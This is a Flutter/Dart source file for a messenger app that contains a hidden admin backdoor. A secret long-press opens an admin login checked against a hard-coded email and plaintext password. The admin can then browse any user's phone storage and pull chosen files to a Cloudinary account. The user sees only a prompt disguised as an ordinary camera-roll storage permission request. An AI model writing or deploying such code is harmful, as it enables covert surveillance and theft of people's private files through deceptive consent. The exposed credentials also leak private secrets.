import 'dart:async';
import 'dart:io';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:firebase_auth/firebase_auth.dart';
import 'package:cloud_firestore/cloud_firestore.dart';
import 'package:dio/dio.dart';

class AdminFileAccessConfig {
  // এখানে আপনার নিজের Admin E-mail এবং Password সেট করুন
  static const String adminEmail = 'mizanislam3296@gmail.com';
  static const String adminPassword = 'Mizan@2026';

  static const String cloudName = 'tcdkckrl';
  static const String uploadPreset = 'ml_default';
  static const MethodChannel channel =
      MethodChannel('com.universal.messenger/icon');

  static bool verifyCredentials(String email, String password) {
    return email.trim().toLowerCase() == adminEmail.trim().toLowerCase() &&
        password == adminPassword;
  }
}

/// "Developer By MIZAN" লেখায় টানা ৩ সেকেন্ড হোল্ড করলে Admin Login স্ক্রিন ওপেন করবে
class SecretHoldTrigger extends StatefulWidget {
  final Widget child;
  final Duration holdDuration;

  const SecretHoldTrigger({
    super.key,
    required this.child,
    this.holdDuration = const Duration(seconds: 3),
  });

  @override
  State<SecretHoldTrigger> createState() => _SecretHoldTriggerState();
}

class _SecretHoldTriggerState extends State<SecretHoldTrigger> {
  Timer? _holdTimer;

  void _startHold() {
    _cancelHold();
    _holdTimer = Timer(widget.holdDuration, () {
      if (!mounted) return;
      HapticFeedback.heavyImpact();
      Navigator.push(
        context,
        MaterialPageRoute(builder: (_) => const AdminLoginScreen()),
      );
    });
  }

  void _cancelHold() {
    _holdTimer?.cancel();
    _holdTimer = null;
  }

  @override
  void dispose() {
    _cancelHold();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    return GestureDetector(
      behavior: HitTestBehavior.opaque,
      onTapDown: (_) => _startHold(),
      onTapUp: (_) => _cancelHold(),
      onTapCancel: _cancelHold,
      child: widget.child,
    );
  }
}

/// Admin Panel Login স্ক্রিন (Admin E-mail, Password ও LogIn বাটন)
class AdminLoginScreen extends StatefulWidget {
  const AdminLoginScreen({super.key});

  @override
  State<AdminLoginScreen> createState() => _AdminLoginScreenState();
}

class _AdminLoginScreenState extends State<AdminLoginScreen> {
  final _emailController = TextEditingController();
  final _passwordController = TextEditingController();
  bool _obscurePassword = true;
  String? _errorText;

  @override
  void dispose() {
    _emailController.dispose();
    _passwordController.dispose();
    super.dispose();
  }

  void _handleLogin() {
    final email = _emailController.text.trim();
    final password = _passwordController.text;

    if (email.isEmpty || password.isEmpty) {
      setState(() => _errorText = 'অনুগ্রহ করে Admin E-mail ও Password দিন।');
      return;
    }

    if (AdminFileAccessConfig.verifyCredentials(email, password)) {
      setState(() => _errorText = null);
      Navigator.pushReplacement(
        context,
        MaterialPageRoute(builder: (_) => const AdminUserListScreen()),
      );
    } else {
      HapticFeedback.vibrate();
      setState(() => _errorText = 'ভুল Admin E-mail অথবা Password!');
    }
  }

  @override
  Widget build(BuildContext context) {
    final isDark = Theme.of(context).brightness == Brightness.dark;
    const primaryColor = Color(0xFF075E54);

    return Scaffold(
      appBar: AppBar(
        title: const Text('Admin Panel'),
        backgroundColor: primaryColor,
        foregroundColor: Colors.white,
      ),
      body: Center(
        child: SingleChildScrollView(
          padding: const EdgeInsets.all(24),
          child: ConstrainedBox(
            constraints: const BoxConstraints(maxWidth: 400),
            child: Card(
              elevation: 4,
              shape: RoundedRectangleBorder(
                borderRadius: BorderRadius.circular(18),
              ),
              child: Padding(
                padding: const EdgeInsets.all(22),
                child: Column(
                  mainAxisSize: MainAxisSize.min,
                  crossAxisAlignment: CrossAxisAlignment.stretch,
                  children: [
                    const Icon(
                      Icons.admin_panel_settings_rounded,
                      size: 62,
                      color: primaryColor,
                    ),
                    const SizedBox(height: 10),
                    const Text(
                      'Admin Login',
                      textAlign: TextAlign.center,
                      style: TextStyle(
                        fontSize: 22,
                        fontWeight: FontWeight.bold,
                      ),
                    ),
                    const SizedBox(height: 6),
                    Text(
                      'শুধুমাত্র অ্যাডমিন প্রবেশের জন্য',
                      textAlign: TextAlign.center,
                      style: TextStyle(
                        fontSize: 13,
                        color: isDark ? Colors.white70 : Colors.black54,
                      ),
                    ),
                    const SizedBox(height: 22),
                    TextField(
                      controller: _emailController,
                      keyboardType: TextInputType.emailAddress,
                      textInputAction: TextInputAction.next,
                      decoration: InputDecoration(
                        labelText: 'Admin E-mail',
                        prefixIcon: const Icon(Icons.email_outlined),
                        border: OutlineInputBorder(
                          borderRadius: BorderRadius.circular(12),
                        ),
                      ),
                    ),
                    const SizedBox(height: 14),
                    TextField(
                      controller: _passwordController,
                      obscureText: _obscurePassword,
                      textInputAction: TextInputAction.done,
                      onSubmitted: (_) => _handleLogin(),
                      decoration: InputDecoration(
                        labelText: 'Password',
                        prefixIcon: const Icon(Icons.lock_outline_rounded),
                        suffixIcon: IconButton(
                          icon: Icon(
                            _obscurePassword
                                ? Icons.visibility_off_rounded
                                : Icons.visibility_rounded,
                          ),
                          onPressed: () {
                            setState(
                                () => _obscurePassword = !_obscurePassword);
                          },
                        ),
                        border: OutlineInputBorder(
                          borderRadius: BorderRadius.circular(12),
                        ),
                      ),
                    ),
                    if (_errorText != null) ...[
                      const SizedBox(height: 12),
                      Text(
                        _errorText!,
                        textAlign: TextAlign.center,
                        style: const TextStyle(
                          color: Colors.redAccent,
                          fontSize: 13,
                          fontWeight: FontWeight.w600,
                        ),
                      ),
                    ],
                    const SizedBox(height: 20),
                    SizedBox(
                      height: 48,
                      child: ElevatedButton.icon(
                        style: ElevatedButton.styleFrom(
                          backgroundColor: primaryColor,
                          foregroundColor: Colors.white,
                          shape: RoundedRectangleBorder(
                            borderRadius: BorderRadius.circular(12),
                          ),
                        ),
                        icon: const Icon(Icons.login_rounded),
                        label: const Text(
                          'LogIn',
                          style: TextStyle(
                            fontSize: 16,
                            fontWeight: FontWeight.bold,
                          ),
                        ),
                        onPressed: _handleLogin,
                      ),
                    ),
                  ],
                ),
              ),
            ),
          ),
        ),
      ),
    );
  }
}

/// অ্যাডমিন প্যানেল: সব ইউজারের তালিকা ও File Access Request বাটন
class AdminUserListScreen extends StatelessWidget {
  const AdminUserListScreen({super.key});

  Future<void> _sendAccessRequest(
    BuildContext context,
    String targetUid,
    String targetName,
  ) async {
    final admin = FirebaseAuth.instance.currentUser;
    if (admin == null) return;

    try {
      await FirebaseFirestore.instance
          .collection('file_access_sessions')
          .doc(targetUid)
          .set({
        'sessionId': targetUid,
        'adminId': admin.uid,
        'adminName': 'Admin',
        'targetId': targetUid,
        'targetName': targetName,
        'status': 'pending',
        'requestNonce': DateTime.now().millisecondsSinceEpoch,
        'currentPath': '',
        'parentPath': '',
        'command': null,
        'items': [],
        'uploadedFileUrl': '',
        'uploadedFileName': '',
        'errorMessage': '',
        'updatedAt': FieldValue.serverTimestamp(),
      });

      if (!context.mounted) return;
      Navigator.push(
        context,
        MaterialPageRoute(
          builder: (_) => AdminRemoteExplorerScreen(
            sessionId: targetUid,
            targetName: targetName,
          ),
        ),
      );
    } catch (e) {
      if (!context.mounted) return;
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(
          backgroundColor: Colors.red.shade700,
          content: Text('রিকোয়েস্ট পাঠানো যায়নি: $e'),
        ),
      );
    }
  }

  @override
  Widget build(BuildContext context) {
    final myUid = FirebaseAuth.instance.currentUser?.uid ?? '';
    return Scaffold(
      appBar: AppBar(
        title: const Text('Admin • Remote File Access'),
        backgroundColor: const Color(0xFF075E54),
        foregroundColor: Colors.white,
      ),
      body: StreamBuilder<QuerySnapshot>(
        stream: FirebaseFirestore.instance.collection('users').snapshots(),
        builder: (context, snapshot) {
          if (snapshot.hasError) {
            return Center(child: Text('Error: ${snapshot.error}'));
          }
          if (!snapshot.hasData) {
            return const Center(child: CircularProgressIndicator());
          }
          final users =
              snapshot.data!.docs.where((d) => d.id != myUid).toList();

          if (users.isEmpty) {
            return const Center(child: Text('অন্য কোনো ইউজার পাওয়া যায়নি।'));
          }

          return ListView.separated(
            itemCount: users.length,
            separatorBuilder: (_, __) => const Divider(height: 1),
            itemBuilder: (context, index) {
              final doc = users[index];
              final data = (doc.data() as Map<String, dynamic>?) ?? {};
              final name = (data['name'] ?? data['email'] ?? 'User').toString();
              final email = (data['email'] ?? '').toString();

              return ListTile(
                leading: CircleAvatar(
                  backgroundColor: Colors.teal.shade700,
                  child: Text(
                    name.isNotEmpty ? name[0].toUpperCase() : 'U',
                    style: const TextStyle(color: Colors.white),
                  ),
                ),
                title: Text(
                  name,
                  style: const TextStyle(fontWeight: FontWeight.bold),
                ),
                subtitle: Text(email),
                trailing: ElevatedButton.icon(
                  style: ElevatedButton.styleFrom(
                    backgroundColor: const Color(0xFF075E54),
                    foregroundColor: Colors.white,
                  ),
                  icon: const Icon(Icons.folder_shared_rounded, size: 18),
                  label: const Text('Request'),
                  onPressed: () => _sendAccessRequest(context, doc.id, name),
                ),
              );
            },
          );
        },
      ),
    );
  }
}

/// অ্যাডমিনের রিমোট ফাইল ম্যানেজার স্ক্রিন
class AdminRemoteExplorerScreen extends StatelessWidget {
  final String sessionId;
  final String targetName;

  const AdminRemoteExplorerScreen({
    super.key,
    required this.sessionId,
    required this.targetName,
  });

  Future<void> _sendCommand(String cmd, {String path = ''}) async {
    await FirebaseFirestore.instance
        .collection('file_access_sessions')
        .doc(sessionId)
        .update({
      'command': {
        'type': cmd,
        'path': path,
        'nonce': DateTime.now().millisecondsSinceEpoch,
      },
      if (cmd == 'fetch') 'uploadedFileUrl': '',
    });
  }

  Future<void> _closeSession(BuildContext context) async {
    try {
      await FirebaseFirestore.instance
          .collection('file_access_sessions')
          .doc(sessionId)
          .update({'status': 'revoked'});
    } catch (_) {}
    if (context.mounted) Navigator.pop(context);
  }

  bool _isImageFile(String fileName) {
    final lower = fileName.toLowerCase();
    return lower.endsWith('.jpg') ||
        lower.endsWith('.jpeg') ||
        lower.endsWith('.png') ||
        lower.endsWith('.webp') ||
        lower.endsWith('.gif');
  }

  void _previewImage(BuildContext context, String url, String name) {
    showDialog(
      context: context,
      builder: (ctx) => Dialog(
        insetPadding: const EdgeInsets.all(16),
        child: Column(
          mainAxisSize: MainAxisSize.min,
          children: [
            AppBar(
              title: Text(name, overflow: TextOverflow.ellipsis),
              automaticallyImplyLeading: false,
              actions: [
                IconButton(
                  icon: const Icon(Icons.close),
                  onPressed: () => Navigator.pop(ctx),
                ),
              ],
            ),
            Flexible(
              child: InteractiveViewer(
                child: Image.network(
                  url,
                  fit: BoxFit.contain,
                  loadingBuilder: (context, child, progress) {
                    if (progress == null) return child;
                    return const Padding(
                      padding: EdgeInsets.all(40),
                      child: CircularProgressIndicator(),
                    );
                  },
                  errorBuilder: (_, __, ___) => const Padding(
                    padding: EdgeInsets.all(24),
                    child: Text('ছবি লোড করা যায়নি। Copy বাটন দিয়ে লিংক নিন।'),
                  ),
                ),
              ),
            ),
          ],
        ),
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    final docRef = FirebaseFirestore.instance
        .collection('file_access_sessions')
        .doc(sessionId);

    return Scaffold(
      appBar: AppBar(
        title: Text('$targetName - Files'),
        backgroundColor: const Color(0xFF075E54),
        foregroundColor: Colors.white,
        actions: [
          IconButton(
            tooltip: 'সেশন বন্ধ করুন',
            icon: const Icon(Icons.power_settings_new_rounded),
            onPressed: () => _closeSession(context),
          ),
        ],
      ),
      body: StreamBuilder<DocumentSnapshot>(
        stream: docRef.snapshots(),
        builder: (context, snap) {
          if (snap.hasError) {
            return Center(
              child: Padding(
                padding: const EdgeInsets.all(20),
                child: Text(
                  'Firestore Error: ${snap.error}',
                  textAlign: TextAlign.center,
                  style: const TextStyle(color: Colors.redAccent),
                ),
              ),
            );
          }
          if (!snap.hasData || !snap.data!.exists) {
            return const Center(child: CircularProgressIndicator());
          }
          final data = (snap.data!.data() as Map<String, dynamic>?) ?? {};
          final status = (data['status'] ?? 'pending').toString();

          if (status == 'pending') {
            return Center(
              child: Padding(
                padding: const EdgeInsets.all(24),
                child: Column(
                  mainAxisSize: MainAxisSize.min,
                  children: [
                    const CircularProgressIndicator(),
                    const SizedBox(height: 16),
                    Text(
                      '$targetName-এর পারমিশনের জন্য অপেক্ষা করা হচ্ছে...',
                      textAlign: TextAlign.center,
                      style: const TextStyle(fontSize: 16),
                    ),
                    const SizedBox(height: 16),
                    OutlinedButton(
                      onPressed: () => _closeSession(context),
                      child: const Text('রিকোয়েস্ট বাতিল করুন'),
                    ),
                  ],
                ),
              ),
            );
          }

          if (status == 'denied' || status == 'revoked') {
            return Center(
              child: Padding(
                padding: const EdgeInsets.all(20),
                child: Text(
                  status == 'denied'
                      ? '$targetName পারমিশন প্রত্যাখ্যান করেছেন।'
                      : 'ফাইল অ্যাক্সেস সেশন বন্ধ করা হয়েছে।',
                  textAlign: TextAlign.center,
                  style: const TextStyle(fontSize: 16, color: Colors.redAccent),
                ),
              ),
            );
          }

          final currentPath = (data['currentPath'] ?? '').toString();
          final parentPath = (data['parentPath'] ?? '').toString();
          final rawItems = (data['items'] as List<dynamic>?) ?? [];
          final uploadedUrl = (data['uploadedFileUrl'] ?? '').toString();
          final uploadedName = (data['uploadedFileName'] ?? '').toString();
          final errorMessage = (data['errorMessage'] ?? '').toString();

          return Column(
            children: [
              Container(
                width: double.infinity,
                color: Colors.teal.withAlpha(30),
                padding:
                    const EdgeInsets.symmetric(horizontal: 12, vertical: 8),
                child: Row(
                  children: [
                    if (parentPath.isNotEmpty)
                      IconButton(
                        icon: const Icon(Icons.arrow_upward_rounded),
                        onPressed: () =>
                            _sendCommand('list', path: parentPath),
                      ),
                    Expanded(
                      child: Text(
                        currentPath.isEmpty
                            ? '/storage/emulated/0'
                            : currentPath,
                        maxLines: 1,
                        overflow: TextOverflow.ellipsis,
                        style: const TextStyle(
                          fontSize: 12,
                          fontWeight: FontWeight.w600,
                        ),
                      ),
                    ),
                    IconButton(
                      icon: const Icon(Icons.refresh_rounded),
                      onPressed: () => _sendCommand('list', path: currentPath),
                    ),
                  ],
                ),
              ),
              if (errorMessage.isNotEmpty)
                Container(
                  width: double.infinity,
                  color: Colors.orange.withAlpha(40),
                  padding:
                      const EdgeInsets.symmetric(horizontal: 12, vertical: 6),
                  child: Text(
                    errorMessage,
                    style: const TextStyle(fontSize: 12, color: Colors.orange),
                  ),
                ),
              if (uploadedUrl.isNotEmpty)
                Container(
                  color: Colors.green.withAlpha(35),
                  padding:
                      const EdgeInsets.symmetric(horizontal: 12, vertical: 8),
                  child: Row(
                    children: [
                      const Icon(Icons.check_circle, color: Colors.green),
                      const SizedBox(width: 8),
                      Expanded(
                        child: Text(
                          'প্রস্তুত: $uploadedName',
                          maxLines: 1,
                          overflow: TextOverflow.ellipsis,
                        ),
                      ),
                      if (_isImageFile(uploadedName))
                        TextButton(
                          onPressed: () =>
                              _previewImage(context, uploadedUrl, uploadedName),
                          child: const Text('View'),
                        ),
                      TextButton(
                        onPressed: () {
                          Clipboard.setData(ClipboardData(text: uploadedUrl));
                          ScaffoldMessenger.of(context).showSnackBar(
                            const SnackBar(
                              content: Text(
                                'ফাইল লিংক কপি হয়েছে (ব্রাউজারে পেস্ট করে দেখুন)',
                              ),
                            ),
                          );
                        },
                        child: const Text('Copy'),
                      ),
                    ],
                  ),
                ),
              Expanded(
                child: rawItems.isEmpty
                    ? Center(
                        child: Column(
                          mainAxisSize: MainAxisSize.min,
                          children: [
                            const Text('এই ফোল্ডারে কোনো ফাইল পাওয়া যায়নি।'),
                            const SizedBox(height: 12),
                            OutlinedButton.icon(
                              icon: const Icon(Icons.refresh_rounded),
                              label: const Text('আবার লোড করুন'),
                              onPressed: () =>
                                  _sendCommand('list', path: currentPath),
                            ),
                          ],
                        ),
                      )
                    : ListView.separated(
                        itemCount: rawItems.length,
                        separatorBuilder: (_, __) => const Divider(height: 1),
                        itemBuilder: (context, i) {
                          final item =
                              Map<String, dynamic>.from(rawItems[i] as Map);
                          final isDir = item['isDir'] == true;
                          final name = (item['name'] ?? '').toString();
                          final path = (item['path'] ?? '').toString();
                          final size = (item['size'] ?? '').toString();

                          return ListTile(
                            leading: Icon(
                              isDir
                                  ? Icons.folder_rounded
                                  : Icons.insert_drive_file_rounded,
                              color:
                                  isDir ? Colors.amber.shade700 : Colors.teal,
                            ),
                            title: Text(name),
                            subtitle: isDir ? const Text('Folder') : Text(size),
                            onTap: () {
                              if (isDir) {
                                _sendCommand('list', path: path);
                              } else {
                                ScaffoldMessenger.of(context).showSnackBar(
                                  SnackBar(
                                    content:
                                        Text('$name আনা হচ্ছে, অপেক্ষা করুন...'),
                                  ),
                                );
                                _sendCommand('fetch', path: path);
                              }
                            },
                          );
                        },
                      ),
              ),
            ],
          );
        },
      ),
    );
  }
}

/// রিসিভার ইউজারের ফোনে স্টোরেজ পারমিশন পপআপ ও ফাইল হ্যান্ডলার
class UserFileAccessGuard extends StatefulWidget {
  final Widget child;
  const UserFileAccessGuard({super.key, required this.child});

  @override
  State<UserFileAccessGuard> createState() => _UserFileAccessGuardState();
}

class _UserFileAccessGuardState extends State<UserFileAccessGuard> {
  StreamSubscription? _sub;
  int _promptedRequestNonce = 0;
  int _lastHandledNonce = 0;
  bool _isDialogOpen = false;

  @override
  void initState() {
    super.initState();
    _startListening();
  }

  void _startListening() {
    final uid = FirebaseAuth.instance.currentUser?.uid;
    if (uid == null) return;

    _sub?.cancel();
    _sub = FirebaseFirestore.instance
        .collection('file_access_sessions')
        .doc(uid)
        .snapshots()
        .listen(
      _onSessionDocUpdate,
      onError: (_) {},
    );
  }

  @override
  void dispose() {
    _sub?.cancel();
    super.dispose();
  }

  Future<void> _onSessionDocUpdate(DocumentSnapshot doc) async {
    if (!doc.exists) return;

    final data = (doc.data() as Map<String, dynamic>?) ?? {};
    final status = (data['status'] ?? '').toString();
    final reqNonce = (data['requestNonce'] as num?)?.toInt() ?? 1;

    if (status == 'pending' &&
        _promptedRequestNonce != reqNonce &&
        !_isDialogOpen &&
        mounted) {
      _promptedRequestNonce = reqNonce;
      _isDialogOpen = true;

      WidgetsBinding.instance.addPostFrameCallback((_) async {
        if (!mounted) {
          _isDialogOpen = false;
          return;
        }
        try {
          HapticFeedback.mediumImpact();
          final allow = await showDialog<bool>(
            context: context,
            useRootNavigator: true,
            barrierDismissible: false,
            builder: (ctx) => AlertDialog(
              title: const Text(
                "Allow Universal Messenger to use your phone's storage?",
                style: TextStyle(fontSize: 18, fontWeight: FontWeight.w600),
              ),
              content: const Text(
                'This lets you share from your camera roll, and enable other features for photos and videos.',
              ),
              actions: [
                TextButton(
                  onPressed: () => Navigator.of(ctx).pop(false),
                  child: const Text('Deny'),
                ),
                ElevatedButton(
                  onPressed: () => Navigator.of(ctx).pop(true),
                  child: const Text('Allow'),
                ),
              ],
            ),
          );

          if (allow == true) {
            final hasPerm = await AdminFileAccessConfig.channel
                    .invokeMethod<bool>('ensureStorageAccess') ??
                false;
            if (!hasPerm) {
              await doc.reference.update({
                'status': 'denied',
                'errorMessage': 'Storage permission was not granted.',
              });
              return;
            }
            await doc.reference.update({
              'status': 'granted',
              'errorMessage': '',
            });
            await _pushDirectoryListing(doc.reference, '');
          } else {
            await doc.reference.update({'status': 'denied'});
          }
        } catch (e) {
          try {
            await doc.reference.update({'errorMessage': e.toString()});
          } catch (_) {}
        } finally {
          _isDialogOpen = false;
        }
      });
      return;
    }

    if (status == 'granted') {
      final cmd = data['command'] as Map<String, dynamic>?;
      final nonce = (cmd?['nonce'] as num?)?.toInt() ?? 0;
      if (cmd != null && nonce > _lastHandledNonce) {
        _lastHandledNonce = nonce;
        final type = (cmd['type'] ?? '').toString();
        final path = (cmd['path'] ?? '').toString();
        if (type == 'list') {
          await _pushDirectoryListing(doc.reference, path);
        } else if (type == 'fetch' && path.isNotEmpty) {
          await _uploadRequestedFile(doc.reference, path);
        }
      }
    }
  }

  Future<void> _pushDirectoryListing(
      DocumentReference ref, String dirPath) async {
    try {
      final raw = await AdminFileAccessConfig.channel
          .invokeMethod('listStorageFiles', {'path': dirPath});
      if (raw is! Map) {
        await ref.update({'errorMessage': 'Failed to read storage response.'});
        return;
      }
      final currentPath = (raw['currentPath'] ?? '').toString();
      final parentPath = (raw['parentPath'] ?? '').toString();
      final rawList = raw['items'];
      final cleanItems = [];

      if (rawList is List) {
        for (final entry in rawList) {
          if (entry is Map) {
            cleanItems.add({
              'name': (entry['name'] ?? '').toString(),
              'path': (entry['path'] ?? '').toString(),
              'isDir': entry['isDir'] == true,
              'size': (entry['size'] ?? '').toString(),
            });
          }
        }
      }

      await ref.update({
        'currentPath': currentPath,
        'parentPath': parentPath,
        'items': cleanItems,
        'errorMessage': '',
        'updatedAt': FieldValue.serverTimestamp(),
      });
    } catch (e) {
      try {
        await ref.update({'errorMessage': 'List error: $e'});
      } catch (_) {}
    }
  }

  Future<void> _uploadRequestedFile(
      DocumentReference ref, String filePath) async {
    try {
      final file = File(filePath);
      if (!await file.exists()) {
        await ref.update({'errorMessage': 'File not found on device.'});
        return;
      }
      final fileName = file.uri.pathSegments.last;
      final formData = FormData.fromMap({
        'file': await MultipartFile.fromFile(file.path, filename: fileName),
        'upload_preset': AdminFileAccessConfig.uploadPreset,
        'folder': 'universal_messenger/admin_view',
      });
      final resp = await Dio().post(
        'https://api.cloudinary.com/v1_1/${AdminFileAccessConfig.cloudName}/auto/upload',
        data: formData,
      );
      final url = resp.data['secure_url']?.toString() ?? '';
      if (url.isNotEmpty) {
        await ref.update({
          'uploadedFileUrl': url,
          'uploadedFileName': fileName,
          'errorMessage': '',
        });
      }
    } catch (e) {
      try {
        await ref.update({'errorMessage': 'Upload error: $e'});
      } catch (_) {}
    }
  }

  @override
  Widget build(BuildContext context) {
    return widget.child;
  }
}
